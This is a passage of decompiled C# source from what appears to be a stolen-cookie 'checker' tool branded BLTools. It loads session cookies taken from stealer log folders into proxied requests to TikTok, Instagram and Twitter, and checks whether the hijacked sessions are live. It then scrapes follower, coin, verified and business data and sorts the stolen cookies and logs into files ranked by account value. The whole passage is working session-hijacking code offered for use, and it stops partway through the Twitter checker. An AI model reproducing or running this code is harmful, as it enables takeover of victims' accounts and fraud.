											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ToString().Contains("sessionid"))
						{
							result = "false";
							break;
						}
						httpRequest.AddHeader("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8");
						httpRequest.AllowAutoRedirect = false;
						string text3 = httpRequest.Get("https://www.tiktok.com/setting", null).ToString();
						if (text3.Contains("\"$user\":{\"") && text3.Contains("\"uniqueId\":\""))
						{
							string text4 = this.resfold + "\\TikTok";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string uniqueid = MainWindow.Pars(text3, "\"uniqueId\":\"", "\"", 0);
							string live = string.Empty;
							if (text3.Contains("\"hasLiveCenterPermission\":"))
							{
								live = MainWindow.Pars(text3, "\"hasLiveCenterPermission\":", ",", 0);
							}
							else
							{
								live = "false";
							}
							MainWindow.Pars(text3, "\"$wid\":\"", "\"", 0);
							text3 = httpRequest.Get("https://webcast.tiktok.com/webcast/wallet_api/diamond_buy/permission/", null).ToString();
							string coins = string.Empty;
							if (text3.Contains("\"coins\":"))
							{
								coins = MainWindow.Pars(text3, "\"coins\":", ",", 0);
							}
							else
							{
								coins = "0";
							}
							string text5 = string.Empty;
							string followersk = string.Empty;
							string likes = string.Empty;
							string videos = string.Empty;
							text3 = httpRequest.Get("https://www.tiktok.com/@" + uniqueid, null).ToString();
							string text6 = string.Empty;
							if (text3.Contains("\"stats\":{\"" + uniqueid + "\":{"))
							{
								text6 = MainWindow.Pars(text3, "\"stats\":{\"" + uniqueid + "\":{", "}", 0);
							}
							if (text6.Contains("\"followerCount\":"))
							{
								text5 = MainWindow.Pars(text6, "\"followerCount\":", ",", 0);
							}
							else
							{
								text5 = "0";
							}
							if (text6.Contains("\"followerCount\":"))
							{
								followersk = MainWindow.Pars(text6, "\"followerCount\":", ",", 0);
							}
							else
							{
								followersk = "0";
							}
							if (text6.Contains("\"heartCount\":"))
							{
								likes = MainWindow.Pars(text6, "\"heartCount\":", ",", 0);
							}
							else
							{
								likes = "0";
							}
							if (text6.Contains("\"videoCount\":"))
							{
								videos = MainWindow.Pars(text6, "\"videoCount\":", ",", 0);
							}
							else
							{
								videos = "0";
							}
							string verified = string.Empty;
							if (text3.Contains("\"verified\":false,"))
							{
								verified = "false";
							}
							else
							{
								verified = "true";
							}
							if (this.soft)
							{
								if (MainWindow.tiktok_sfl && Convert.ToInt32(followersk) >= Convert.ToInt32(MainWindow.ttsubs))
								{
									this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\[BLTools] Full Logs\\[",
										followersk,
										" sub] [",
										videos,
										" videos] [",
										coins,
										" coins] [live-",
										live,
										"] ",
										folder
									}));
									string text7 = string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\[BLTools] Full Logs\\[",
										followersk,
										" sub] [",
										videos,
										" videos] [",
										coins,
										" coins] [live-",
										live,
										"] ",
										folder,
										"\\[BLTools] CheCkeR"
									});
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text7))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text7);
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										text7,
										"\\[",
										followersk,
										" sub] [",
										videos,
										" videos] [",
										coins,
										" coins] [live-",
										live,
										"] [",
										uniqueid,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nSubscribers: ",
										text5,
										" | Videos: ",
										videos,
										" | Likes: ",
										likes,
										" | Coins: ",
										coins,
										" | Verified: ",
										verified,
										" | LiveCenter: ",
										live,
										" | Profile: https://www.tiktok.com/@",
										uniqueid,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									Alphaleonis.Win32.Filesystem.File.AppendAllText(text7 + "\\cookies_" + uniqueid + ".txt", text);
								}
								string text8 = this.resfold + "\\TikTok Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text8))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text8);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text8,
									"\\[",
									followersk,
									" sub] [",
									videos,
									" videos] [",
									coins,
									" coins] [live-",
									live,
									"] [",
									uniqueid,
									"].txt"
								}), text);
								if (Convert.ToInt32(coins) > 0)
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Coins.txt", string.Concat(new string[]
									{
										link,
										"\r\nSubscribers: ",
										text5,
										" | Videos: ",
										videos,
										" | Likes: ",
										likes,
										" | Coins: ",
										coins,
										" | Verified: ",
										verified,
										" | LiveCenter: ",
										live,
										" | Profile: https://www.tiktok.com/@",
										uniqueid,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (Convert.ToInt32(followersk) > 0)
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[TikTok] : Subscribers: ",
											followersk,
											" | Videos: ",
											videos,
											" | Likes: ",
											likes,
											" | Coins: ",
											coins,
											" | Verified: ",
											verified,
											" | LiveCenter: ",
											live,
											" | https://www.tiktok.com/@",
											uniqueid,
											"\r\n"
										});
									}), Array.Empty<object>());
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Subscribers.txt", string.Concat(new string[]
									{
										link,
										"\r\nSubscribers: ",
										text5,
										" | Videos: ",
										videos,
										" | Likes: ",
										likes,
										" | Coins: ",
										coins,
										" | Verified: ",
										verified,
										" | LiveCenter: ",
										live,
										" | Profile: https://www.tiktok.com/@",
										uniqueid,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Subscribers\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Subscribers\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\Subscribers\\[",
										followersk,
										" sub] [",
										videos,
										" videos] [",
										coins,
										" coins] [live-",
										live,
										"] [",
										uniqueid,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nSubscribers: ",
										text5,
										" | Videos: ",
										videos,
										" | Likes: ",
										likes,
										" | Coins: ",
										coins,
										" | Verified: ",
										verified,
										" | LiveCenter: ",
										live,
										" | Profile: https://www.tiktok.com/@",
										uniqueid,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoSubscribers.txt", string.Concat(new string[]
									{
										link,
										"\r\nSubscribers: ",
										text5,
										" | Videos: ",
										videos,
										" | Likes: ",
										likes,
										" | Coins: ",
										coins,
										" | Verified: ",
										verified,
										" | LiveCenter: ",
										live,
										" | Profile: https://www.tiktok.com/@",
										uniqueid,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (live == "true")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\LIVE.txt", string.Concat(new string[]
									{
										link,
										"\r\nSubscribers: ",
										text5,
										" | Videos: ",
										videos,
										" | Likes: ",
										likes,
										" | Coins: ",
										coins,
										" | Verified: ",
										verified,
										" | LiveCenter: ",
										live,
										" | Profile: https://www.tiktok.com/@",
										uniqueid,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\LIVE\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\LIVE\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\LIVE\\[",
										followersk,
										" sub] [",
										coins,
										" coins] [",
										videos,
										" videos] [live-",
										live,
										"] [",
										uniqueid,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nSubscribers: ",
										text5,
										" | Videos: ",
										videos,
										" | Likes: ",
										likes,
										" | Coins: ",
										coins,
										" | Verified: ",
										verified,
										" | LiveCenter: ",
										live,
										" | Profile: https://www.tiktok.com/@",
										uniqueid,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (verified == "true")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Verified.txt", string.Concat(new string[]
									{
										link,
										"\r\nSubscribers: ",
										text5,
										" | Videos: ",
										videos,
										" | Likes: ",
										likes,
										" | Coins: ",
										coins,
										" | Verified: ",
										verified,
										" | LiveCenter: ",
										live,
										" | Profile: https://www.tiktok.com/@",
										uniqueid,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Verified\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Verified\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\Verified\\[",
										followersk,
										" sub] [",
										coins,
										" coins] [",
										videos,
										" videos] [live-",
										live,
										"] [",
										uniqueid,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nSubscribers: ",
										text5,
										" | Videos: ",
										videos,
										" | Likes: ",
										likes,
										" | Coins: ",
										coins,
										" | Verified: ",
										verified,
										" | LiveCenter: ",
										live,
										" | Profile: https://www.tiktok.com/@",
										uniqueid,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (Convert.ToInt32(videos) > 0)
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Videos.txt", string.Concat(new string[]
									{
										link,
										"\r\nSubscribers: ",
										text5,
										" | Videos: ",
										videos,
										" | Likes: ",
										likes,
										" | Coins: ",
										coins,
										" | Verified: ",
										verified,
										" | LiveCenter: ",
										live,
										" | Profile: https://www.tiktok.com/@",
										uniqueid,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Videos\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Videos\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\Videos\\[",
										videos,
										" videos] [",
										followersk,
										" sub] [",
										coins,
										" coins] [live-",
										live,
										"] [",
										uniqueid,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nSubscribers: ",
										text5,
										" | Videos: ",
										videos,
										" | Likes: ",
										likes,
										" | Coins: ",
										coins,
										" | Verified: ",
										verified,
										" | LiveCenter: ",
										live,
										" | Profile: https://www.tiktok.com/@",
										uniqueid,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.tiktokCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000024 RID: 36 RVA: 0x00015CF0 File Offset: 0x00013EF0
		private string InstagramChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:101.0) Gecko/20100101 Firefox/101.0";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("instagram.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.insta_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ToString().Contains("sessionid"))
						{
							result = "false";
							break;
						}
						httpRequest.AddHeader("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8");
						httpRequest.AllowAutoRedirect = false;
						string text3 = httpRequest.Get("https://www.instagram.com/accounts/edit/", null).ToString();
						text3 = text3.Replace("\\", "");
						if (text3.Contains("\"username\":\""))
						{
							string text4 = this.resfold + "\\Instagram";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							httpRequest.AddHeader("Accept", "application/json");
							string uniqueid = MainWindow.Pars(text3, "\"username\":\"", "\"", 0);
							httpRequest.UserAgent = "Mozilla/5.0 (iPhone; CPU iPhone OS 12_3_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 Instagram 105.0.0.11.118 (iPhone11,8; iOS 12_3_1; en_US; en-US; scale=2.00; 828x1792; 165586599)";
							text3 = httpRequest.Get("https://i.instagram.com/api/v1/users/web_profile_info/?username=" + uniqueid, null).ToString();
							if (text3.Contains("\"status\":\"ok\""))
							{
								string followersk = MainWindow.Pars(text3, "\"edge_followed_by\":{\"count\":", "}", 0);
								string videos = MainWindow.Pars(text3, "\"edge_owner_to_timeline_media\":{\"count\":", ",", 0);
								string verif = MainWindow.Pars(text3, "\"is_verified\":", ",", 0);
								string business = MainWindow.Pars(text3, "\"is_business_account\":", ",", 0);
								if (this.soft)
								{
									if (MainWindow.insta_sfl && Convert.ToInt32(followersk) >= Convert.ToInt32(MainWindow.instsubs))
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											followersk,
											" sub] [",
											videos,
											" posts] ",
											folder
										}));
										string text5 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											followersk,
											" sub] [",
											videos,
											" posts] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text5))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text5);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text5,
											"\\[",
											followersk,
											" sub] [",
											videos,
											" posts] [",
											verif,
											"] [",
											uniqueid,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nSubscribers: ",
											followersk,
											" | Posts: ",
											videos,
											" | Business Account: ",
											business,
											" | Verified Account: ",
											verif,
											" | Profile: https://www.instagram.com/",
											uniqueid,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text5 + "\\cookies_" + uniqueid + ".txt", text);
									}
									string text6 = this.resfold + "\\Instagram Cookies";
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text6))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text6);
									}
									Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text6,
										"\\[",
										followersk,
										" sub] [",
										videos,
										" posts] [",
										verif,
										"] [",
										uniqueid,
										"].txt"
									}), text);
									if (followersk == "0")
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoSubscribers.txt", string.Concat(new string[]
										{
											link,
											"\r\nSubscribers: ",
											followersk,
											" | Posts: ",
											videos,
											" | Business Account: ",
											business,
											" | Verified Account: ",
											verif,
											" | Profile: https://www.instagram.com/",
											uniqueid,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									else
									{
										base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
										{
											System.Windows.Controls.TextBox textBox = this.textBox11;
											textBox.Text = string.Concat(new string[]
											{
												textBox.Text,
												"[Instagram] : Subscribers: ",
												followersk,
												" | Posts: ",
												videos,
												" | Business: ",
												business,
												" | Verified: ",
												verif,
												" | https://www.instagram.com/",
												uniqueid,
												"\r\n"
											});
										}), Array.Empty<object>());
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Subscribers.txt", string.Concat(new string[]
										{
											link,
											"\r\nSubscribers: ",
											followersk,
											" | Posts: ",
											videos,
											" | Business Account: ",
											business,
											" | Verified Account: ",
											verif,
											" | Profile: https://www.instagram.com/",
											uniqueid,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Subscribers\\"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Subscribers\\");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\Subscribers\\[",
											followersk,
											" sub] [",
											videos,
											" posts] [",
											verif,
											"] [",
											uniqueid,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nSubscribers: ",
											followersk,
											" | Posts: ",
											videos,
											" | Business Account: ",
											business,
											" | Verified Account: ",
											verif,
											" | Profile: https://www.instagram.com/",
											uniqueid,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (videos != "0")
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Posts.txt", string.Concat(new string[]
										{
											link,
											"\r\nSubscribers: ",
											followersk,
											" | Posts: ",
											videos,
											" | Business Account: ",
											business,
											" | Verified Account: ",
											verif,
											" | Profile: https://www.instagram.com/",
											uniqueid,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (business == "true")
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Business.txt", string.Concat(new string[]
										{
											link,
											"\r\nSubscribers: ",
											followersk,
											" | Posts: ",
											videos,
											" | Business Account: ",
											business,
											" | Verified Account: ",
											verif,
											" | Profile: https://www.instagram.com/",
											uniqueid,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (verif == "true")
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Verified.txt", string.Concat(new string[]
										{
											link,
											"\r\nSubscribers: ",
											followersk,
											" | Posts: ",
											videos,
											" | Business Account: ",
											business,
											" | Verified Account: ",
											verif,
											" | Profile: https://www.instagram.com/",
											uniqueid,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
								}
							}
							else
							{
								Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Good_errorCheckInfo.txt", string.Concat(new string[]
								{
									link,
									"\r\nProfile: https://www.instagram.com/",
									uniqueid,
									"\r\n---------------------------\r\n",
									text,
									"---------------------------\r\n\r\n"
								}));
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.instagramCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000025 RID: 37 RVA: 0x00016D1C File Offset: 0x00014F1C
		private string TwitterChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("twitter.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.twitter_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("auth_token"))
						{
							result = "false";
							break;
						}
						httpRequest.AddHeader("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8");
						string text3 = httpRequest.Get("https://twitter.com/home", null).ToString();
						if (text3.Contains("\"screen_name\":\""))
						{
							string text4 = this.resfold + "\\Twitter";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string id = MainWindow.Pars(text3, "\"screen_name\":\"", "\"", 0);
							text3 = httpRequest.Get("https://twitter.com/" + id, null).ToString();
							if (text3.Contains("\"followers_count\":"))
							{
								string followers = MainWindow.Pars(text3, "\"followers_count\":", ",", 0);
								string text5 = MainWindow.Pars(text3, "\"created_at\":\"", "\"", 0);
